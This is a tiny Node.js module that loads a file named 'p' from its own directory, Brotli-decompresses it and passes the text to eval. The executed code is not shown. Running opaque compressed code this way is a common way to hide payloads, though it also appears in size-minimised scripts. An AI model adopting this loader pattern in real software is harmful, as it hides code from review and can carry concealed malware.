import fs from'node:fs'
import z from'zlib'
eval(z.brotliDecompressSync(fs.readFileSync(new URL('p',import.meta.url))).toString())
